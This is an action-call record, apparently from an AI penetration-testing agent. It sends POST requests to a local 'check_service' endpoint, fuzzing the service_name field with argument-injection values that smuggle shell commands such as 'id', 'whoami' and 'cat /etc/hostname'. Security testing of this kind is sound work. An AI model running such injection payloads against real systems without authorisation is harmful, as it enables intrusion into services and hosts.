# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"body":"{\"service_name\":\"{{params(p)}}\"}","concurrent":1,"content-type":"application/json","fuzztag":true,"max-requests":6,"method":"POST","timeout":20,"url":"http://127.0.0.1:32976/check_service","variables":{"p":["-t custom id","-t custom whoami","-t custom pwd","-t ps id","-t custom cat /etc/hostname","--help"]}},"identifier":"custom_type_injection"}
```

